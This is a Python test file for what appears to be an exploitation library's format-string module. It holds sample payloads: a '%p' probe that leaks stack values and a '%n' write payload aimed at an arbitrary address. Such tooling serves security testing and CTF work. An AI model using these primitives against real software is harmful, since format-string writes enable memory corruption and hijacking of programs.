from zerokit import fmtstr


def test_offset_probe_shape():
    payload = fmtstr.offset_probe(max_args=4, marker=b"AAAA")
    assert payload == b"AAAA.%1$p.%2$p.%3$p.%4$p"


def test_find_marker_offset():
    # simulate a target that echoed back pointer-looking values where
    # position 3 happens to equal our 4-byte marker interpreted as LE int
    marker = b"AAAA"
    marker_as_int = int.from_bytes(marker, "little")
    leaked = ["0x7fffeeee1111", "0x5555000010a0", hex(marker_as_int), "0x1"]
    assert fmtstr.find_marker_offset(leaked, marker=marker) == 3


def test_find_marker_offset_not_found():
    leaked = ["0x1", "0x2", "0x3"]
    assert fmtstr.find_marker_offset(leaked, marker=b"AAAA") == -1


def test_write_payload_contains_address_and_offset():
    payload = fmtstr.write_payload(offset=6, address=0x404040, value=1337)
    assert payload.startswith((0x404040).to_bytes(4, "little"))
    assert b"%6$n" in payload
